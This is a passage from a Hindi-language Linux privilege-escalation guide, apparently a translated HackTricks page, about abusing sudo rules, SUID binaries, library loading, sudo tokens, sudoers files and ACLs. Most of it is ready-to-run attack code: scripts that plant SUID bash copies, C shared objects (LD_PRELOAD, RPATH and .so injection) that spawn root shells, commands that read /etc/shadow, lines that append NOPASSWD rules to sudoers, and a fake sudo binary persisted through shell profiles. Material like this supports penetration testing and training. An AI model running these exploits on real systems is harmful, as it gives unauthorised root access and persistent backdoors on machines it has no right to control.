Terraform सिमलिंक का समाधान करता है और असली `/root/root.txt` को हमलावर के पढ़ने योग्य गंतव्य पर कॉपी करता है। इसी तरीके से पहले से डेस्टिनेशन सिमलिंक बनाकर विशेषाधिकार-प्राप्त पाथ में **लिखने** के लिए भी इसका इस्तेमाल किया जा सकता है (जैसे, प्रोवाइडर के डेस्टिनेशन पाथ को `/etc/cron.d/` के अंदर इंगित करना)।

### requiretty / !requiretty

कुछ पुराने डिस्ट्रीब्यूशन में, sudo को `requiretty` के साथ कॉन्फ़िगर किया जा सकता है, जो sudo को केवल इंटरैक्टिव TTY से चलने देता है। अगर `!requiretty` सेट हो (या यह विकल्प मौजूद न हो), तो sudo को रिवर्स शेल, क्रॉन जॉब या स्क्रिप्ट जैसे गैर-इंटरैक्टिव संदर्भों से चलाया जा सकता है।

```bash
Defaults !requiretty
```

यह अपने आप में कोई प्रत्यक्ष भेद्यता नहीं है, लेकिन इससे उन परिस्थितियों का दायरा बढ़ जाता है जिनमें पूर्ण PTY की आवश्यकता के बिना sudo नियमों का दुरुपयोग किया जा सकता है।

### <span class="translation-source-anchor" id="sudo-env_keeppath--insecure-secure_path--path-hijack"></span>Sudo env_keep+=PATH / असुरक्षित secure_path → PATH हाइजैक

अगर `sudo -l` में `env_keep+=PATH` दिखे या `secure_path` में हमलावर के लिखने योग्य एंट्रियाँ हों (जैसे, `/home/<user>/bin`), तो sudo-अनुमत लक्ष्य के भीतर बिना पूर्ण पाथ वाला बाहरी कमांड छाया जा सकता है।<sup>[[3]](#references)</sup> प्रभावी `secure_path` अनुपस्थित हो, तो उसकी भी समीक्षा करें **यदि** कमांड का sudo एनवायरनमेंट कॉलर-नियंत्रित `PATH` को सुरक्षित रखता है; केवल इसकी अनुपस्थिति से यह साबित नहीं होता कि ऐसा होता है। अनुमत स्क्रिप्ट को चलाए बिना पढ़ें, फिर सटीक RunAs और आर्ग्युमेंट नियम, प्रभावी कमांड सर्च पाथ, और कमांड के नाम वाली पहले की किसी लिखने योग्य तथा ट्रैवर्स की जा सकने वाली डायरेक्टरी की पुष्टि करें। ऑथेंटिकेशन, `NOEXEC`, शेल बिल्ट-इन और पूर्ण कमांड पाथ नतीजे को बदल सकते हैं।

- आवश्यकताएँ: ऐसा sudo नियम (अक्सर `NOPASSWD`) जो ऐसी स्क्रिप्ट/बाइनरी चलाता हो जो पूर्ण पाथ के बिना कमांड (`free`, `df`, `ps` आदि) चलाती हो, और PATH की ऐसी लिखने योग्य एंट्री जिसे पहले खोजा जाता हो।

```bash
cat > ~/bin/free <<'EOF'
#!/bin/bash
chmod +s /bin/bash
EOF
chmod +x ~/bin/free
sudo /usr/local/bin/system_status.sh   # calls free → runs our trojan
bash -p                                # root shell via SUID bit
```

### <span class="translation-source-anchor" id="sudo-execution-bypassing-paths"></span>पाथ के ज़रिए sudo निष्पादन को बायपास करना
दूसरी फ़ाइलें पढ़ने के लिए **जाएँ** या **सिमलिंक** का उपयोग करें। उदाहरण के लिए, sudoers फ़ाइल में: _hacker10 ALL= (root) /bin/less /var/log/\*_

```bash
sudo less /var/logs/anything
less>:e /etc/shadow #Jump to read other files using privileged less
```

```bash
ln /etc/shadow /var/log/new
sudo less /var/log/new #Use symlinks to read any file
```

अगर **वाइल्डकार्ड** इस्तेमाल किया गया है (\*), तो यह और भी आसान है:

```bash
sudo less /var/log/../../etc/shadow #Read shadow
sudo less /var/log/something /etc/shadow #Red 2 files
```

**बचाव के उपाय**: [https://blog.compass-security.com/2012/10/dangerous-sudoers-entries-part-5-recapitulation/](https://blog.compass-security.com/2012/10/dangerous-sudoers-entries-part-5-recapitulation/)

### <span class="translation-source-anchor" id="sudo-commandsuid-binary-without-command-path"></span>कमांड पाथ के बिना Sudo कमांड/SUID बाइनरी

यदि **sudo अनुमति** किसी एक कमांड को **पाथ बताए बिना** दी गई है: _hacker10 ALL= (root) less_ तो आप PATH वेरिएबल बदलकर इसका फायदा उठा सकते हैं

```bash
export PATH=/tmp:$PATH
#Put your backdoor in /tmp and name it "less"
sudo less
```

इस तकनीक का इस्तेमाल तब भी किया जा सकता है, जब कोई **suid** बाइनरी **उसका पाथ बताए बिना कोई दूसरी कमांड चलाती है (हमेशा जाँचें कि** _**strings**_ **किसी अजीब SUID बाइनरी की सामग्री**)।

[निष्पादन के लिए पेलोड के उदाहरण।](../../processes-crontab-systemd-dbus/payloads-to-execute.md)

### <span class="translation-source-anchor" id="suid-binary-with-command-path"></span>कमांड पाथ वाली SUID बाइनरी

यदि **suid** बाइनरी **पाथ बताते हुए कोई दूसरी कमांड चलाती है**, तो आप उस कमांड के नाम से **एक फ़ंक्शन निर्यात** करने की कोशिश कर सकते हैं, जिसे suid फ़ाइल कॉल कर रही है।

उदाहरण के लिए, यदि कोई suid बाइनरी _**/usr/sbin/service apache2 start**_ कॉल करती है, तो आपको फ़ंक्शन बनाने और उसे निर्यात करने की कोशिश करनी होगी:

```bash
function /usr/sbin/service() { cp /bin/bash /tmp && chmod +s /tmp/bash && /tmp/bash -p; }
export -f /usr/sbin/service
```

फिर, जब आप suid बाइनरी को कॉल करेंगे, तो यह फ़ंक्शन निष्पादित होगा

### <span class="translation-source-anchor" id="custom-suid-copy-wrappers"></span>कस्टम SUID कॉपी रैपर

ऐसी रूट-मालिकाना SUID यूटिलिटी, जो स्रोत और गंतव्य पाथ स्वीकार करती है, दो अलग-अलग ट्रस्ट बाउंड्री पार कर सकती है। अगर यह किसी भी आर्ग्युमेंट से शेल कमांड बनाती है (उदाहरण के लिए, बनाए गए `cp` कमांड को `system()` में भेजकर), तो शेल मेटाकैरेक्टर इसके प्रभावी विशेषाधिकारों के साथ कोई दूसरी कमांड चला सकते हैं। भले ही यह शेल के बिना सुरक्षित रूप से `cp` चलाती हो, लेकिन अप्रतिबंधित गंतव्य से `/etc/passwd` जैसी फ़ाइलों में मनमाना विशेषाधिकार-प्राप्त लेखन संभव हो सकता है। रैपर के आर्ग्युमेंट हैंडलिंग, प्रभावी UID के व्यवहार, गंतव्य पर प्रतिबंधों, और इस बात की जाँच करें कि कॉपी की गई फ़ाइल में कॉलर द्वारा नियंत्रित सामग्री बनी रहती है या नहीं; सामान्य `cp` त्रुटि या केवल SUID बिट इनमें से किसी भी पथ का प्रमाण नहीं है। किसी भी मैन्युअल परीक्षण से पहले बाइनरी और अनुमतियों की निष्क्रिय रूप से जाँच करें।

### <span class="translation-source-anchor" id="writable-script-executed-by-a-suid-wrapper"></span>SUID रैपर द्वारा निष्पादित की जाने वाली लिखने योग्य स्क्रिप्ट

कस्टम ऐप में एक आम गलत कॉन्फ़िगरेशन यह है कि रूट-मालिकाना SUID बाइनरी रैपर कोई स्क्रिप्ट चलाता है, जबकि वह स्क्रिप्ट स्वयं कम विशेषाधिकार वाले उपयोगकर्ताओं के लिए लिखने योग्य होती है।

सामान्य पैटर्न:

```c
int main(void) {
    system("/bin/bash /usr/local/bin/backup.sh");
}
```

यदि `/usr/local/bin/backup.sh` लिखने योग्य है, तो आप उसमें पेलोड कमांड जोड़कर SUID रैपर चला सकते हैं:

```bash
echo 'cp /bin/bash /var/tmp/rootbash; chmod 4755 /var/tmp/rootbash' >> /usr/local/bin/backup.sh
/usr/local/bin/backup_wrap
/var/tmp/rootbash -p
```

त्वरित जाँच:

```bash
find / -perm -4000 -type f 2>/dev/null
strings /path/to/suid_wrapper | grep -E '/bin/bash|\\.sh'
ls -l /usr/local/bin/backup.sh
```

यह अटैक पाथ खास तौर पर `/usr/local/bin` में दिए गए “मेंटेनेंस”/“बैकअप” रैपरों में आम है।

### <span class="translation-source-anchor" id="ld_preload--ld_library_path"></span>LD_PRELOAD और **LD_LIBRARY_PATH**

**LD_PRELOAD** एनवायरनमेंट वेरिएबल का उपयोग एक या अधिक साझा लाइब्रेरी (.so फ़ाइलों) को निर्दिष्ट करने के लिए किया जाता है, जिन्हें लोडर अन्य सभी लाइब्रेरी से पहले लोड करता है, जिसमें मानक C लाइब्रेरी (`libc.so`) भी शामिल है। इस प्रक्रिया को लाइब्रेरी प्रीलोडिंग कहते हैं।

हालाँकि, सिस्टम की सुरक्षा बनाए रखने और इस सुविधा के दुरुपयोग को रोकने के लिए, विशेष रूप से **suid/sgid** एक्ज़ीक्यूटेबल के मामले में, सिस्टम कुछ शर्तें लागू करता है:

- लोडर उन एक्ज़ीक्यूटेबल के लिए **LD_PRELOAD** को अनदेखा करता है, जिनमें वास्तविक उपयोगकर्ता ID (_ruid_) प्रभावी उपयोगकर्ता ID (_euid_) से मेल नहीं करती।
- suid/sgid वाले एक्ज़ीक्यूटेबल के लिए, केवल मानक पाथ में मौजूद वे लाइब्रेरी प्रीलोड की जाती हैं, जिनमें स्वयं भी suid/sgid सेट हो।

यदि आपके पास `sudo` के साथ कमांड चलाने की क्षमता है और `sudo -l` के आउटपुट में **env_keep+=LD_PRELOAD** कथन शामिल है, तो विशेषाधिकार वृद्धि हो सकती है। यह कॉन्फ़िगरेशन **LD_PRELOAD** पर्यावरण चर को बनाए रखने और पहचानने की अनुमति देता है, यहाँ तक कि `sudo` के साथ कमांड चलाने पर भी, जिससे संभावित रूप से उन्नत विशेषाधिकारों के साथ मनमाना कोड चल सकता है।<sup>[[9]](#references)</sup>

```
Defaults        env_keep += LD_PRELOAD
```

इस नाम से सहेजें: **/tmp/pe.c**

```c
#include <stdio.h>
#include <sys/types.h>
#include <stdlib.h>

void _init() {
    unsetenv("LD_PRELOAD");
    setgid(0);
    setuid(0);
    system("/bin/bash");
}
```

इसके बाद, इसे **कंपाइल करें** :

```bash
cd /tmp
gcc -fPIC -shared -o pe.so pe.c -nostartfiles
```

अंत में, इसे चलाकर **विशेषाधिकार बढ़ाएँ**

```bash
sudo LD_PRELOAD=./pe.so <COMMAND> #Use any command you can run with sudo
```

> [!CAUTION]
> यदि हमलावर **LD_LIBRARY_PATH** पर्यावरण चर को नियंत्रित करता है, तो इसी तरह के प्रिविलेज एस्केलेशन का दुरुपयोग किया जा सकता है, क्योंकि वह उस पथ को नियंत्रित करता है जहाँ लाइब्रेरी खोजी जाएँगी।

```c
#include <stdio.h>
#include <stdlib.h>

static void hijack() __attribute__((constructor));

void hijack() {
        unsetenv("LD_LIBRARY_PATH");
        setresuid(0,0,0);
        system("/bin/bash -p");
}
```

```bash
# Compile & execute
cd /tmp
gcc -o /tmp/libcrypt.so.1 -shared -fPIC /home/user/tools/sudo/library_path.c
sudo LD_LIBRARY_PATH=/tmp <COMMAND>
```

### <span class="translation-source-anchor" id="suid-binary--so-injection"></span>SUID बाइनरी – .so इंजेक्शन

जब **SUID** अनुमतियों वाली कोई असामान्य बाइनरी मिले, तो यह जाँचना अच्छा रहता है कि क्या वह **.so** फ़ाइलों को सही ढंग से लोड कर रही है। इसे निम्न कमांड चलाकर जाँचा जा सकता है:<sup>[[17]](#references)</sup>

```bash
strace <SUID-BINARY> 2>&1 | grep -i -E "open|access|no such file"
```

उदाहरण के लिए, _"open(“/path/to/.config/libcalc.so”, O_RDONLY) = -1 ENOENT (ऐसी कोई फ़ाइल या डायरेक्टरी नहीं)"_ जैसी त्रुटि मिलने से संभावित शोषण का संकेत मिलता है।

इसका शोषण करने के लिए, उदाहरण के तौर पर _"/path/to/.config/libcalc.c"_ नाम की C फ़ाइल बनाएँ, जिसमें निम्न कोड हो:

```c
#include <stdio.h>
#include <stdlib.h>

static void inject() __attribute__((constructor));

void inject(){
    system("cp /bin/bash /tmp/bash && chmod +s /tmp/bash && /tmp/bash -p");
}
```

कंपाइल और निष्पादित किए जाने पर, इस कोड का उद्देश्य फ़ाइल अनुमतियों में बदलाव करके और उन्नत विशेषाधिकारों के साथ शेल चलाकर विशेषाधिकार बढ़ाना है।

ऊपर दी गई C फ़ाइल को साझा ऑब्जेक्ट (.so) फ़ाइल में कंपाइल करें:

```bash
gcc -shared -o /path/to/.config/libcalc.so -fPIC /path/to/.config/libcalc.c
```

अंत में, प्रभावित SUID बाइनरी चलाने से एक्सप्लॉइट सक्रिय होना चाहिए, जिससे सिस्टम से संभावित रूप से समझौता हो सकता है।

## <span class="translation-source-anchor" id="shared-object-hijacking"></span>साझा ऑब्जेक्ट हाइजैकिंग

```bash
# Lets find a SUID using a non-standard library
ldd some_suid
something.so => /lib/x86_64-linux-gnu/something.so

# The SUID also loads libraries from a custom location where we can write
readelf -d payroll  | grep PATH
0x000000000000001d (RUNPATH)            Library runpath: [/development]
```

अब जब हमें ऐसी SUID बाइनरी मिल गई है जो उस फ़ोल्डर से लाइब्रेरी लोड करती है जिसमें हम लिख सकते हैं, तो उस फ़ोल्डर में आवश्यक नाम वाली लाइब्रेरी बनाएँ:

```c
//gcc src.c -fPIC -shared -o /development/libshared.so
#include <stdio.h>
#include <stdlib.h>

static void hijack() __attribute__((constructor));

void hijack() {
        setresuid(0,0,0);
        system("/bin/bash -p");
}
```

यदि आपको ऐसी त्रुटि मिले

```shell-session
./suid_bin: symbol lookup error: ./suid_bin: undefined symbol: a_function_name
```

तो इसका अर्थ है कि आपके द्वारा बनाई गई लाइब्रेरी में `a_function_name` नाम का फ़ंक्शन होना आवश्यक है।

### GTFOBins

[**GTFOBins**](https://gtfobins.github.io) Unix बाइनरी की एक चुनी हुई सूची है, जिनका उपयोग हमलावर स्थानीय सुरक्षा प्रतिबंधों को दरकिनार करने के लिए कर सकते हैं। [**GTFOArgs**](https://gtfoargs.github.io/) भी ऐसी ही सूची है, लेकिन उन मामलों के लिए जहाँ आप किसी कमांड में **केवल आर्ग्युमेंट इंजेक्ट कर सकते हैं**।

यह परियोजना Unix बाइनरी के वैध कार्यों का संग्रह करती है, जिनका दुरुपयोग प्रतिबंधित शेल से बाहर निकलने, उन्नत विशेषाधिकार हासिल करने या बनाए रखने, फ़ाइलें स्थानांतरित करने, बाइंड और रिवर्स शेल शुरू करने तथा अन्य पोस्ट-एक्सप्लॉइटेशन कार्यों को सुगम बनाने के लिए किया जा सकता है।

```bash
gdb -nx -ex '!sh' -ex quit
sudo mysql -e '! /bin/sh'
strace -o /dev/null /bin/sh
sudo awk 'BEGIN {system("/bin/sh")}'
```


{{#ref}}
https://gtfobins.github.io/
{{#endref}}


{{#ref}}
https://gtfoargs.github.io/
{{#endref}}

### FallOfSudo

यदि आप `sudo -l` चला सकते हैं, तो किसी भी sudo नियम का शोषण करने का तरीका खोजने के लिए [**FallOfSudo**](https://github.com/CyberOne-Security/FallofSudo) टूल का उपयोग कर सकते हैं।

### <span class="translation-source-anchor" id="reusing-sudo-tokens"></span>Sudo टोकन का पुनः उपयोग

ऐसी स्थिति में जब आपके पास **sudo एक्सेस** हो लेकिन पासवर्ड न हो, तो आप **sudo कमांड के निष्पादन की प्रतीक्षा करके और फिर सेशन टोकन हाईजैक करके** विशेषाधिकार बढ़ा सकते हैं।<sup>[[18]](#references)</sup>

विशेषाधिकार बढ़ाने की आवश्यकताएँ:

- आपके पास पहले से उपयोगकर्ता "_sampleuser_" के रूप में एक शेल है
- "_sampleuser_" ने **`sudo` का उपयोग किया हो** और **पिछले 15 मिनट** में कोई कमांड निष्पादित की हो (डिफ़ॉल्ट रूप से, यह sudo टोकन की अवधि है, जो हमें कोई पासवर्ड दर्ज किए बिना `sudo` का उपयोग करने देता है)
- `cat /proc/sys/kernel/yama/ptrace_scope` का मान 0 है
- `gdb` उपलब्ध है (आप इसे अपलोड कर सकते हैं)

(आप `ptrace_scope` को अस्थायी रूप से `echo 0 | sudo tee /proc/sys/kernel/yama/ptrace_scope` से सक्षम कर सकते हैं, या `/etc/sysctl.d/10-ptrace.conf` में बदलाव करके और `kernel.yama.ptrace_scope = 0` सेट करके इसे स्थायी रूप से सक्षम कर सकते हैं)

यदि ये सभी आवश्यकताएँ पूरी होती हैं, **तो आप इस तरीके से विशेषाधिकार बढ़ा सकते हैं:** [**https://github.com/nongiach/sudo_inject**](https://github.com/nongiach/sudo_inject)

- **पहला एक्सप्लॉइट** (`exploit.sh`) _/tmp_ में `activate_sudo_token` बाइनरी बनाएगा। आप इसका उपयोग **अपने सेशन में sudo टोकन सक्रिय करने** के लिए कर सकते हैं (आपको अपने आप रूट शेल नहीं मिलेगा; `sudo su` चलाएँ):

```bash
bash exploit.sh
/tmp/activate_sudo_token
sudo su
```

- **दूसरा एक्सप्लॉइट** (`exploit_v2.sh`) _/tmp_ में एक sh शेल बनाएगा, जिसका **स्वामित्व root के पास होगा और जिस पर setuid सेट होगा**

```bash
bash exploit_v2.sh
/tmp/sh -p
```

- **तीसरा एक्सप्लॉइट** (`exploit_v3.sh`) एक **sudoers फ़ाइल बनाएगा** , जिससे **sudo टोकन की अवधि अनंत हो जाएगी और सभी उपयोगकर्ता sudo का उपयोग कर सकेंगे**

```bash
bash exploit_v3.sh
sudo su
```

### <span class="translation-source-anchor" id="varrunsudotsusername"></span>/var/run/sudo/ts/\<उपयोगकर्ता नाम>

यदि फ़ोल्डर में या उसके भीतर बनी किसी भी फ़ाइल पर आपके पास **लिखने की अनुमति** है, तो आप [**write_sudo_token**](https://github.com/nongiach/sudo_inject/tree/master/extra_tools) बाइनरी का उपयोग करके **किसी उपयोगकर्ता और PID के लिए sudo टोकन बना** सकते हैं।\
उदाहरण के लिए, यदि आप _/var/run/sudo/ts/sampleuser_ फ़ाइल को ओवरराइट कर सकते हैं और उस उपयोगकर्ता के रूप में आपके पास PID 1234 वाला शेल है, तो पासवर्ड जाने बिना इस तरह **sudo विशेषाधिकार प्राप्त** कर सकते हैं:

```bash
./write_sudo_token 1234 > /var/run/sudo/ts/sampleuser
```

### /etc/sudoers, /etc/sudoers.d

`/etc/sudoers` फ़ाइल और `/etc/sudoers.d` के भीतर की फ़ाइलें निर्धारित करती हैं कि कौन `sudo` का उपयोग कर सकता है और कैसे। डिफ़ॉल्ट रूप से इन फ़ाइलों को **केवल root उपयोगकर्ता और root समूह पढ़ सकते हैं**।\
**यदि** आप यह फ़ाइल **पढ़** सकते हैं, तो आप **कुछ दिलचस्प जानकारी प्राप्त** कर सकते हैं; और यदि आप कोई फ़ाइल **लिख** सकते हैं, तो आप **विशेषाधिकार बढ़ा** सकते हैं।

```bash
ls -l /etc/sudoers /etc/sudoers.d/
ls -ld /etc/sudoers.d/
```

यदि आप लिख सकते हैं, तो इस अनुमति का दुरुपयोग कर सकते हैं

```bash
echo "$(whoami) ALL=(ALL) NOPASSWD: ALL" >> /etc/sudoers
echo "$(whoami) ALL=(ALL) NOPASSWD: ALL" >> /etc/sudoers.d/README
```

इन अनुमतियों का दुरुपयोग करने का एक और तरीका:

```bash
# makes it so every terminal can sudo
echo "Defaults !tty_tickets" > /etc/sudoers.d/win
# makes it so sudo never times out
echo "Defaults timestamp_timeout=-1" >> /etc/sudoers.d/win
```

### DOAS

`sudo` बाइनरी के कुछ विकल्प भी हैं, जैसे OpenBSD के लिए `doas`; इसका कॉन्फ़िगरेशन `/etc/doas.conf` में जाँचना न भूलें

```bash
permit nopass demo as root cmd vim
permit nopass demo as root cmd python3
permit nopass keepenv demo as root cmd /opt/backup.sh
```

यदि `doas` किसी एडिटर या इंटरप्रेटर की अनुमति देता है, तो GTFOBins-शैली के एस्केप के लिए जाँचें:

```bash
doas vim
:!/bin/sh
```

मूल Python-आधारित `dstat` के लिए रूट-सक्षम `doas` नियम के तहत प्लगइन-पथ की भी समीक्षा करना उचित है। इसके [मैनुअल](https://github.com/dstat-real/dstat/blob/master/docs/dstat.1) और [सोर्स](https://github.com/dstat-real/dstat/blob/master/dstat) में `/usr/share/dstat/` और `/usr/local/share/dstat/` को `dstat_*.py` प्लगइनों के स्थानों में सूचीबद्ध किया गया है। यदि मौजूदा उपयोगकर्ता उस स्थान में लिख सकता है और उसे खोज सकता है जिसका इंस्टॉल किए गए बिल्ड द्वारा वास्तव में उपयोग किया जाता है, तो चुना गया प्लगइन `doas` RunAs पहचान के साथ चल सकता है। प्रभावी नियम, उस बिल्ड में प्लगइन लुकअप, डायरेक्टरी और पैरेंट की अनुमतियों या ACLs, और यह पुष्टि करें कि कॉलर कोई प्लगइन चुन सकता है या नहीं; केवल `dstat` नियम या लिखने योग्य डायरेक्टरी होना महज़ एक सुराग है। अन्य `dstat` कार्यान्वयन अलग प्लगइन प्रणालियों का उपयोग कर सकते हैं। प्लगइन लोड किए बिना मेटाडेटा का निष्क्रिय रूप से निरीक्षण करें।

### <span class="translation-source-anchor" id="sudo-hijacking"></span>Sudo हाइजैकिंग

यदि आपको पता है कि **कोई उपयोगकर्ता आम तौर पर किसी मशीन से जुड़ता है और विशेषाधिकार बढ़ाने के लिए `sudo` का उपयोग करता है** , और आपको उस उपयोगकर्ता के संदर्भ में शेल मिल गया है, तो आप **एक नया sudo एक्ज़ीक्यूटेबल बना सकते हैं** जो आपका कोड रूट के रूप में और फिर उपयोगकर्ता का कमांड चलाएगा। फिर, उपयोगकर्ता के संदर्भ में **$PATH को संशोधित करें** (उदाहरण के लिए .bash_profile में नया पथ जोड़कर), ताकि जब उपयोगकर्ता sudo चलाए, तो आपका sudo एक्ज़ीक्यूटेबल चले।

ध्यान दें कि यदि उपयोगकर्ता कोई अलग शेल (bash नहीं) इस्तेमाल करता है, तो नया पथ जोड़ने के लिए आपको अन्य फ़ाइलें संशोधित करनी होंगी। उदाहरण के लिए[ sudo-piggyback](https://github.com/APTy/sudo-piggyback) `~/.bashrc`, `~/.zshrc`, `~/.bash_profile` को संशोधित करता है। आप [bashdoor.py](https://github.com/n00py/pOSt-eX/blob/master/empire_modules/bashdoor.py) में एक और उदाहरण पा सकते हैं

या कुछ ऐसा चलाकर:

```bash
cat >/tmp/sudo <<EOF
#!/bin/bash
/usr/bin/sudo whoami > /tmp/privesc
/usr/bin/sudo "\$@"
EOF
chmod +x /tmp/sudo
echo ‘export PATH=/tmp:$PATH’ >> $HOME/.zshenv # or ".bashrc" or any other

# From the victim
zsh
echo $PATH
sudo ls
```

## <span class="translation-source-anchor" id="shared-library"></span>शेयर्ड लाइब्रेरी

### ld.so

फ़ाइल `/etc/ld.so.conf` बताती है कि **लोड की गई कॉन्फ़िगरेशन फ़ाइलें कहाँ से आती हैं**। आम तौर पर, इस फ़ाइल में यह पथ होता है: `include /etc/ld.so.conf.d/*.conf`

इसका अर्थ है कि `/etc/ld.so.conf.d/*.conf` की कॉन्फ़िगरेशन फ़ाइलें पढ़ी जाएँगी। ये कॉन्फ़िगरेशन फ़ाइलें **अन्य फ़ोल्डरों की ओर संकेत करती हैं** , जहाँ **लाइब्रेरी** **खोजी** जाएँगी। उदाहरण के लिए, `/etc/ld.so.conf.d/libc.conf` की सामग्री `/usr/local/lib` है। **इसका अर्थ है कि सिस्टम `/usr/local/lib` के अंदर लाइब्रेरी खोजेगा**।

यदि किसी कारण से **किसी उपयोगकर्ता के पास** बताए गए किसी भी पथ पर लिखने की अनुमति है: `/etc/ld.so.conf`, `/etc/ld.so.conf.d/`, `/etc/ld.so.conf.d/` के अंदर कोई भी फ़ाइल, या `/etc/ld.so.conf.d/*.conf` की कॉन्फ़िगरेशन फ़ाइल में बताया गया कोई भी फ़ोल्डर, तो वह विशेषाधिकार बढ़ाने में सक्षम हो सकता है।\
निम्नलिखित पृष्ठ पर **इस गलत कॉन्फ़िगरेशन का फायदा कैसे उठाएँ** , यह देखें:


{{#ref}}
../../interesting-files-permissions/ld.so.conf-example.md
{{#endref}}

### RPATH

```
level15@nebula:/home/flag15$ readelf -d flag15 | egrep "NEEDED|RPATH"
 0x00000001 (NEEDED)                     Shared library: [libc.so.6]
 0x0000000f (RPATH)                      Library rpath: [/var/tmp/flag15]

level15@nebula:/home/flag15$ ldd ./flag15
 linux-gate.so.1 =>  (0x0068c000)
 libc.so.6 => /lib/i386-linux-gnu/libc.so.6 (0x00110000)
 /lib/ld-linux.so.2 (0x005bb000)
```

लाइब्रेरी को `/var/tmp/flag15/` में कॉपी करने पर, `RPATH` वेरिएबल में निर्दिष्ट होने के कारण प्रोग्राम इसी स्थान वाली लाइब्रेरी का उपयोग करेगा।

```
level15@nebula:/home/flag15$ cp /lib/i386-linux-gnu/libc.so.6 /var/tmp/flag15/

level15@nebula:/home/flag15$ ldd ./flag15
 linux-gate.so.1 =>  (0x005b0000)
 libc.so.6 => /var/tmp/flag15/libc.so.6 (0x00110000)
 /lib/ld-linux.so.2 (0x00737000)
```

फिर `/var/tmp` में `gcc -fPIC -shared -static-libgcc -Wl,--version-script=version,-Bstatic exploit.c -o libc.so.6` के साथ एक दुर्भावनापूर्ण लाइब्रेरी बनाएँ

```c
#include<stdlib.h>
#define SHELL "/bin/sh"

int __libc_start_main(int (*main) (int, char **, char **), int argc, char ** ubp_av, void (*init) (void), void (*fini) (void), void (*rtld_fini) (void), void (* stack_end))
{
 char *file = SHELL;
 char *argv[] = {SHELL,0};
 setresuid(geteuid(),geteuid(), geteuid());
 execve(file,argv,0);
}
```

## <span class="translation-source-anchor" id="capabilities"></span>क्षमताएँ

Linux capabilities किसी प्रक्रिया को उपलब्ध रूट विशेषाधिकारों का **एक उपसमुच्चय प्रदान करती हैं**। इससे रूट **विशेषाधिकार छोटे और अलग-अलग हिस्सों में बँट जाते हैं**। इसके बाद इनमें से प्रत्येक हिस्से को प्रक्रियाओं को स्वतंत्र रूप से दिया जा सकता है। इस तरह विशेषाधिकारों का पूरा समूह सीमित हो जाता है, जिससे शोषण का जोखिम घटता है।\
क्षमताओं और उनके दुरुपयोग के तरीकों के बारे में **और जानने के लिए** यह पृष्ठ पढ़ें:


{{#ref}}
../../interesting-files-permissions/linux-capabilities.md
{{#endref}}

## <span class="translation-source-anchor" id="directory-permissions"></span>निर्देशिका अनुमतियाँ

किसी निर्देशिका में **"execute" बिट** का अर्थ है कि संबंधित उपयोगकर्ता फ़ोल्डर में "**cd**" कर सकता है।\
**"read"** बिट का अर्थ है कि उपयोगकर्ता **फ़ाइलों** को **सूचीबद्ध** कर सकता है, और **"write"** बिट का अर्थ है कि उपयोगकर्ता **हटा** सकता है और नई **फ़ाइलें** **बना** सकता है।

## <span class="translation-source-anchor" id="acls"></span>ACL

एक्सेस कंट्रोल लिस्ट (ACL) विवेकाधीन अनुमतियों की द्वितीयक परत हैं, जो **पारंपरिक ugo/rwx अनुमतियों को बदल सकती हैं**। ये अनुमतियाँ ऐसे विशिष्ट उपयोगकर्ताओं को अधिकार देने या न देने की सुविधा देकर फ़ाइलों या निर्देशिकाओं तक पहुँच पर नियंत्रण बढ़ाती हैं, जो स्वामी नहीं हैं या समूह का हिस्सा नहीं हैं। इस स्तर की **सूक्ष्मता अधिक सटीक पहुँच प्रबंधन सुनिश्चित करती है**। अधिक जानकारी [**यहाँ**](https://linuxconfig.org/how-to-manage-acls-on-linux) मिल सकती है।<sup>[[19]](#references)</sup>

किसी फ़ाइल पर उपयोगकर्ता "kali" को पढ़ने और लिखने की अनुमतियाँ **दें** :

```bash
setfacl -m u:kali:rw file.txt
#Set it in /etc/sudoers or /etc/sudoers.d/README (if the dir is included)

setfacl -b file.txt #Remove the ACL of the file
```

सिस्टम से विशिष्ट ACL वाली फ़ाइलें **प्राप्त करें** :

```bash
getfacl -t -s -R -p /bin /etc /home /opt /root /sbin /usr /tmp 2>/dev/null
```

### <span class="translation-source-anchor" id="hidden-acl-backdoor-on-sudoers-drop-ins"></span>sudoers ड्रॉप-इन में छिपा ACL बैकडोर

एक आम गलत कॉन्फ़िगरेशन यह है कि `/etc/sudoers.d/` में रूट के स्वामित्व वाली `440` मोड की फ़ाइल ACL के ज़रिए कम विशेषाधिकार वाले उपयोगकर्ता को फिर भी लिखने की अनुमति देती है।

```bash
ls -l /etc/sudoers.d/*
getfacl /etc/sudoers.d/<file>
```

अगर आपको `user:alice:rw-` जैसा कुछ दिखे, तो प्रतिबंधात्मक मोड बिट्स के बावजूद उपयोगकर्ता sudo नियम जोड़ सकता है:

```bash
echo 'alice ALL=(ALL) NOPASSWD:ALL' >> /etc/sudoers.d/<file>
visudo -cf /etc/sudoers.d/<file>
sudo -l
```

यह ACL के ज़रिए टिके रहने/विशेषाधिकार बढ़ाने का एक गंभीर प्रभाव वाला रास्ता है, क्योंकि केवल `ls -l` से की गई समीक्षा में इसे आसानी से नज़रअंदाज़ किया जा सकता है।

## <span class="translation-source-anchor" id="open-shell-sessions"></span>खुले शेल सत्र

अलग-अलग उपयोगकर्ताओं के बीच GNU Screen की पहुँच केवल उसके संस्करण पर नहीं, बल्कि **चल रहे सत्र के कॉन्फ़िगरेशन और ACL** पर निर्भर करती है। [GNU Screen का दस्तावेज़ बताता है](https://www.gnu.org/software/screen/manual/html_node/Multiuser-Session.html) कि इसे multiuser समर्थन के साथ बनाया जाना चाहिए; `multiuser on` और `acladd` या उपयुक्त `aclchg` अनुमति से कोई दूसरा उपयोगकर्ता जुड़ सकता है। सत्र को अलग-अलग उपयोगकर्ताओं के बीच खोजने के लिए [मैनुअल setuid-root की भी आवश्यकता बताता है](https://www.gnu.org/software/screen/manual/html_node/Invoking-Screen.html)। केवल रूट के स्वामित्व वाला दिखाई देने वाला सॉकेट या SUID `screen` बाइनरी यह साबित नहीं करता कि रूट शेल से जुड़ा जा सकता है। पुष्टि करें कि लाइव सत्र बहु-उपयोगकर्ता वाला है, मौजूदा उपयोगकर्ता के पास प्रभावी इनपुट/कमांड अनुमति है, और उस सत्र का शेल विशेषाधिकार-प्राप्त स्वामी के रूप में चलता है—तभी इसे विशेषाधिकार-वृद्धि मानें।

### <span class="translation-source-anchor" id="screen-sessions-hijacking"></span>screen सत्रों पर कब्ज़ा

**screen सत्रों की सूची बनाएँ**

```bash
screen -ls
screen -ls <username>/ # Show another user' screen sessions

# Socket locations (some systems expose one as symlink of the other)
ls /run/screen/ /var/run/screen/ 2>/dev/null
```

